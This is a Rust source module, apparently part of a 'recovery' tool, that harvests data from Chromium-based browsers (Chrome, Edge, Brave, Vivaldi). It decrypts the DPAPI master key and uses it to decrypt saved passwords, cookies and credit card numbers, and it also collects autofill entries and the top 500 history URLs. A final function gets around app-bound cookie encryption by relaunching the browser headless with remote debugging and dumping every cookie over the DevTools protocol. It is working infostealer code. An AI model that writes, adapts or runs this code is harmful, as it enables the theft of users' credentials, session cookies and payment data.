use anyhow::Result;
use shared::models::recovery::{Autofill, Cookie, Credential, CreditCard, History};
use super::utils::{safe_cleanup_sqlite, safe_copy_sqlite};

#[cfg(windows)]
pub fn get_master_key(local_state_path: &str) -> Result<Vec<u8>, anyhow::Error> {
    use base64::{Engine as _, engine::general_purpose::STANDARD};
    use serde_json::Value;
    use std::fs;
    use windows::Win32::Security::Cryptography::{
        CRYPT_INTEGER_BLOB, CRYPTPROTECT_UI_FORBIDDEN, CryptUnprotectData,
    };

    let content = fs::read_to_string(local_state_path)?;
    let json: Value = serde_json::from_str(&content)?;

    let encrypted_key_b64 = json["os_crypt"]["encrypted_key"]
        .as_str()
        .ok_or_else(|| anyhow::anyhow!("encrypted_key not found in Local State"))?;

    let encrypted_key = STANDARD.decode(encrypted_key_b64)?;

    if encrypted_key.len() < 5 || &encrypted_key[0..5] != b"DPAPI" {
        return Err(anyhow::anyhow!(
            "Invalid master key format (missing DPAPI prefix)"
        ));
    }

    let mut data_in = CRYPT_INTEGER_BLOB {
        cbData: (encrypted_key.len() - 5) as u32,
        pbData: encrypted_key[5..].as_ptr() as *mut u8,
    };

    let mut data_out = CRYPT_INTEGER_BLOB::default();

    unsafe {
        CryptUnprotectData(
            &mut data_in,
            None,
            None,
            None,
            None,
            CRYPTPROTECT_UI_FORBIDDEN,
            &mut data_out,
        )
        .map_err(|e| anyhow::anyhow!("CryptUnprotectData failed: {}", e))?;
    }

    let key = unsafe { std::slice::from_raw_parts(data_out.pbData, data_out.cbData as usize) };
    let result = key.to_vec();

    unsafe {
        let _ = windows::Win32::Foundation::LocalFree(windows::Win32::Foundation::HLOCAL(
            data_out.pbData as _,
        ));
    }

    Ok(result)
}

#[cfg(windows)]
pub fn decrypt_chromium_password(
    encrypted_value: &[u8],
    master_key: &[u8],
) -> Result<String, anyhow::Error> {
    use aes_gcm::{
        Aes256Gcm, Key, Nonce,
        aead::{Aead, KeyInit},
    };

    if encrypted_value.len() < 15 {
        return Err(anyhow::anyhow!("Encrypted value too short"));
    }

    let prefix = &encrypted_value[0..3];
    if prefix != b"v10" && prefix != b"v11" {
        return Err(anyhow::anyhow!("Unknown encryption prefix: {:?}", prefix));
    }

    let nonce_bytes = &encrypted_value[3..15];
    let ciphertext = &encrypted_value[15..];

    let key = Key::<Aes256Gcm>::from_slice(master_key);
    let cipher = Aes256Gcm::new(key);
    let nonce = Nonce::from_slice(nonce_bytes);

    let decrypted = cipher
        .decrypt(nonce, ciphertext)
        .map_err(|e| anyhow::anyhow!("AES GCM decryption failed: {:?}", e))?;

    String::from_utf8(decrypted).map_err(|e| anyhow::anyhow!("UTF8 parse failed: {}", e))
}

#[cfg(windows)]
pub fn extract_chromium_credentials(
    login_data_path: &str,
    master_key: &[u8],
    browser_name: &str,
) -> Result<Vec<Credential>, anyhow::Error> {
    let temp_db = format!(
        "{}_{}_temp.sqlite",
        std::env::temp_dir().to_string_lossy(),
        browser_name.replace(" ", "_")
    );
    safe_copy_sqlite(login_data_path, &temp_db)?;
    let mut creds = Vec::new();
    {
        let conn = rusqlite::Connection::open(&temp_db)?;
        let mut stmt =
            conn.prepare("SELECT origin_url, username_value, password_value FROM logins")?;
        let mut rows = stmt.query([])?;
        while let Some(row) = rows.next()? {
            let url: String = row.get(0)?;
            let username: String = row.get(1)?;
            let password_encrypted: Vec<u8> = row.get(2)?;
            if !username.is_empty() && !password_encrypted.is_empty() {
                if let Ok(password) = decrypt_chromium_password(&password_encrypted, master_key) {
                    creds.push(Credential {
                        browser: browser_name.to_string(),
                        url,
                        username,
                        password,
                    });
                }
            }
        }
    }
    safe_cleanup_sqlite(&temp_db);
    Ok(creds)
}

#[cfg(windows)]
pub fn extract_chromium_cookies(
    cookies_path: &str,
    master_key: &[u8],
    browser_name: &str,
) -> Result<Vec<Cookie>, anyhow::Error> {
    let temp_db = format!(
        "{}_{}_cookies_temp.sqlite",
        std::env::temp_dir().to_string_lossy(),
        browser_name.replace(" ", "_")
    );
    safe_copy_sqlite(cookies_path, &temp_db)?;
    let mut cookies = Vec::new();
    {
        let conn = rusqlite::Connection::open(&temp_db)?;
        let mut stmt = conn.prepare("SELECT host_key, name, encrypted_value, path, expires_utc, is_secure, is_httponly FROM cookies")?;
        let mut rows = stmt.query([])?;
        while let Some(row) = rows.next()? {
            let host_key: String = row.get(0).unwrap_or_default();
            let name: String = row.get(1).unwrap_or_default();
            let encrypted_value: Vec<u8> = row.get(2).unwrap_or_default();
            let path: String = row.get(3).unwrap_or_default();
            let expires_utc: i64 = row.get(4).unwrap_or_default();
            let is_secure: bool = row.get(5).unwrap_or_default();
            let is_httponly: bool = row.get(6).unwrap_or_default();

            if !host_key.is_empty() && !encrypted_value.is_empty() {
                if let Ok(value) = decrypt_chromium_password(&encrypted_value, master_key) {
                    cookies.push(Cookie {
                        browser: browser_name.to_string(),
                        host: host_key,
                        name,
                        value,
                        path,
                        expires_utc,
                        is_secure,
                        is_httponly,
                    });
                }
            }
        }
    }
    safe_cleanup_sqlite(&temp_db);
    Ok(cookies)
}

#[cfg(windows)]
pub fn extract_chromium_credit_cards(
    web_data_path: &str,
    master_key: &[u8],
    browser_name: &str,
) -> Result<Vec<CreditCard>, anyhow::Error> {
    let temp_db = format!(
        "{}_{}_cc_temp.sqlite",
        std::env::temp_dir().to_string_lossy(),
        browser_name.replace(" ", "_")
    );
    safe_copy_sqlite(web_data_path, &temp_db)?;
    let mut cards = Vec::new();
    {
        let conn = rusqlite::Connection::open(&temp_db)?;
        let mut stmt = conn.prepare("SELECT name_on_card, expiration_month, expiration_year, card_number_encrypted FROM credit_cards")?;
        let mut rows = stmt.query([])?;
        while let Some(row) = rows.next()? {
            let name: String = row.get(0).unwrap_or_default();
            let month: String = match row.get::<_, i64>(1) {
                Ok(v) => v.to_string(),
                Err(_) => row.get::<_, String>(1).unwrap_or_else(|_| "0".to_string()),
            };
            let year: String = match row.get::<_, i64>(2) {
                Ok(v) => v.to_string(),
                Err(_) => row.get::<_, String>(2).unwrap_or_else(|_| "0".to_string()),
            };
            let encrypted_value: Vec<u8> = row.get(3).unwrap_or_default();

            if !encrypted_value.is_empty() {
                if let Ok(number) = decrypt_chromium_password(&encrypted_value, master_key) {
                    cards.push(CreditCard {
                        browser: browser_name.to_string(),
                        name,
                        month,
                        year,
                        number,
                    });
                }
            }
        }
    }
    safe_cleanup_sqlite(&temp_db);
    Ok(cards)
}

#[cfg(windows)]
pub fn extract_chromium_autofill(
    web_data_path: &str,
    browser_name: &str,
) -> Result<Vec<Autofill>, anyhow::Error> {
    let temp_db = format!(
        "{}_{}_autofill_temp.sqlite",
        std::env::temp_dir().to_string_lossy(),
        browser_name.replace(" ", "_")
    );
    safe_copy_sqlite(web_data_path, &temp_db)?;
    let mut autofill = Vec::new();
    {
        let conn = rusqlite::Connection::open(&temp_db)?;
        let mut stmt = conn.prepare("SELECT name, value FROM autofill")?;
        let mut rows = stmt.query([])?;
        while let Some(row) = rows.next()? {
            let name: String = row.get(0).unwrap_or_default();
            let value: String = row.get(1).unwrap_or_default();
            if !name.is_empty() && !value.is_empty() {
                autofill.push(Autofill {
                    browser: browser_name.to_string(),
                    name,
                    value,
                });
            }
        }
    }
    safe_cleanup_sqlite(&temp_db);
    Ok(autofill)
}

#[cfg(windows)]
pub fn extract_chromium_history(
    history_path: &str,
    browser_name: &str,
) -> Result<Vec<History>, anyhow::Error> {
    let temp_db = format!(
        "{}_{}_history_temp.sqlite",
        std::env::temp_dir().to_string_lossy(),
        browser_name.replace(" ", "_")
    );
    safe_copy_sqlite(history_path, &temp_db)?;
    let mut history = Vec::new();
    {
        let conn = rusqlite::Connection::open(&temp_db)?;
        let mut stmt = conn.prepare(
            "SELECT url, title, visit_count FROM urls ORDER BY visit_count DESC LIMIT 500",
        )?;
        let mut rows = stmt.query([])?;
        while let Some(row) = rows.next()? {
            let url: String = row.get(0).unwrap_or_default();
            let title: String = row.get(1).unwrap_or_default();
            let visits: i64 = row.get(2).unwrap_or_default();
            if !url.is_empty() {
                history.push(History {
                    browser: browser_name.to_string(),
                    url,
                    title,
                    visits,
                });
            }
        }
    }
    safe_cleanup_sqlite(&temp_db);
    Ok(history)
}

#[cfg(windows)]
pub fn get_chromium_executable_path(browser: &str) -> Option<String> {
    use winreg::RegKey;
    use winreg::enums::*;
    let hklm = RegKey::predef(HKEY_LOCAL_MACHINE);
    let key_path = match browser {
        "Chrome" => "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\chrome.exe",
        "Edge" => "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\msedge.exe",
        "Brave" => "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\brave.exe",
        "Vivaldi" => "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\vivaldi.exe",
        _ => return None,
    };
    if let Ok(key) = hklm.open_subkey(key_path) {
        if let Ok(path) = key.get_value::<String, _>("") {
            return Some(path);
        }
    }
    None
}

#[cfg(windows)]
pub async fn extract_appbound_cookies_cdp(
    user_data_path: &str,
    browser_executable: &str,
    browser_name: &str,
    profile_dir: &str,
) -> Result<Vec<Cookie>, anyhow::Error> {
    use futures_util::{SinkExt, StreamExt};
    use serde_json::{Value, json};
    use std::time::Duration;
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    use tokio::process::Command;
    use tokio_tungstenite::{connect_async, tungstenite::protocol::Message};

    let temp_dir = std::env::temp_dir().join(format!(
        "{}_{}_cdp",
        browser_name.replace(" ", "_"),
        profile_dir.replace(" ", "_")
    ));
    if temp_dir.exists() {
        let _ = std::fs::remove_dir_all(&temp_dir);
    }
    std::fs::create_dir_all(&temp_dir)?;

    let src_profile = std::path::Path::new(user_data_path).join(profile_dir);
    let dst_profile = temp_dir.join(profile_dir);
    std::fs::create_dir_all(&dst_profile)?;

    let src_cookies = src_profile.join("Network\\Cookies");
    let dst_cookies_dir = dst_profile.join("Network");
    std::fs::create_dir_all(&dst_cookies_dir)?;
    if src_cookies.exists() {
        let _ = std::fs::copy(&src_cookies, dst_cookies_dir.join("Cookies"));
    }

    let src_local_state = std::path::Path::new(user_data_path).join("Local State");
    if src_local_state.exists() {
        let _ = std::fs::copy(&src_local_state, temp_dir.join("Local State"));
    }

    let mut child = Command::new(browser_executable)
        .arg("--headless=new")
        .arg("--disable-gpu")
        .arg(format!("--user-data-dir={}", temp_dir.display()))
        .arg(format!("--profile-directory={}", profile_dir))
        .arg("--remote-debugging-port=9222")
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .spawn()?;

    tokio::time::sleep(Duration::from_millis(1500)).await;

    let mut ws_url = String::new();
    if let Ok(mut stream) = tokio::net::TcpStream::connect("127.0.0.1:9222").await {
        let request = "GET /json HTTP/1.1\r\nHost: 127.0.0.1:9222\r\nConnection: close\r\n\r\n";
        let _ = stream.write_all(request.as_bytes()).await;
        let mut response = String::new();
        let _ = stream.read_to_string(&mut response).await;
        if let Some(body) = response.split("\r\n\r\n").nth(1) {
            if let Ok(resp) = serde_json::from_str::<Value>(body) {
                if let Some(url) = resp[0]["webSocketDebuggerUrl"].as_str() {
                    ws_url = url.to_string();
                }
            }
        }
    }

    let mut cookies = Vec::new();

    if !ws_url.is_empty() {
        if let Ok((mut ws_stream, _)) = connect_async(&ws_url).await {
            let payload = json!({
                "id": 1,
                "method": "Network.getAllCookies"
            });

            if ws_stream
                .send(Message::Text(payload.to_string().into()))
                .await
                .is_ok()
            {
                if let Some(msg) = ws_stream.next().await {
                    if let Ok(Message::Text(text)) = msg {
                        if let Ok(response) = serde_json::from_str::<Value>(&text.to_string()) {
                            if let Some(cookie_array) = response["result"]["cookies"].as_array() {
                                for c in cookie_array {
                                    cookies.push(Cookie {
                                        browser: format!("{} ({})", browser_name, profile_dir),
                                        host: c["domain"].as_str().unwrap_or_default().to_string(),
                                        name: c["name"].as_str().unwrap_or_default().to_string(),
                                        value: c["value"].as_str().unwrap_or_default().to_string(),
                                        path: c["path"].as_str().unwrap_or_default().to_string(),
                                        expires_utc: c["expires"].as_f64().unwrap_or_default()
                                            as i64,
                                        is_secure: c["secure"].as_bool().unwrap_or_default(),
                                        is_httponly: c["httpOnly"].as_bool().unwrap_or_default(),
                                    });
                                }
                            }
                        }
                    }
                }
            }
        }
    }

    let _ = child.kill().await;
    let _ = std::fs::remove_dir_all(&temp_dir);

    Ok(cookies)
}
